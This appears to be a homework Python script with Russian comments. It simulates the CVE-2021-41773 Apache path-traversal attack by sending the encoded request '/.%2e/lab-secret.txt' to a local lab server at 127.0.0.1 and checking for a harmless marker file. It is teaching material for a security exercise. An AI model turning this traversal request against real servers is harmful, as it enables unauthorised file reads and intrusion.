#!/usr/bin/env python3
"""Безопасный локальный PoC-симулятор CVE-2021-41773.

Запрос отправляется только на 127.0.0.1:8080.
Скрипт не принимает удалённый адрес назначения.
"""
import http.client

HOST = "127.0.0.1"
PORT = 8080
REQUEST_PATH = "/.%2e/lab-secret.txt"
EXPECTED_MARKER = "LAB-ONLY: this is a harmless traversal demonstration file."


def main() -> None:
    print("[*] CVE-2021-41773 — локальная демонстрация Path Traversal")
    print(f"[*] Цель: http://{HOST}:{PORT}")
    print("[*] Отправка тестового HTTP GET-запроса...")

    connection = http.client.HTTPConnection(HOST, PORT, timeout=3)
    try:
        # http.client отправляет request-target без предварительной
        # нормализации URL библиотекой высокого уровня.
        connection.request(
            "GET",
            REQUEST_PATH,
            headers={"User-Agent": "Homework10-Local-PoC/1.0"},
        )
        response = connection.getresponse()
        body = response.read(4096).decode("utf-8", errors="replace")
        status = response.status
    except (OSError, TimeoutError) as exc:
        print(f"[-] Не удалось подключиться к локальному серверу: {exc}")
        print("    Сначала запустите: python3 lab_server.py")
        return
    finally:
        connection.close()

    if status == 200 and EXPECTED_MARKER in body:
        print("[+] Потенциальная уязвимость смоделирована: тестовый файл прочитан через traversal-путь.")
        print(f"[+] Ответ сервера: {body.strip()}")
        print("[!] Результат относится только к учебному симулятору, а не к реальному Apache.")
    else:
        print(f"[-] Ожидаемый тестовый маркер не обнаружен. HTTP-код: {status}")
        print("[!] Это не является проверкой реального Apache.")


if __name__ == "__main__":
    main()
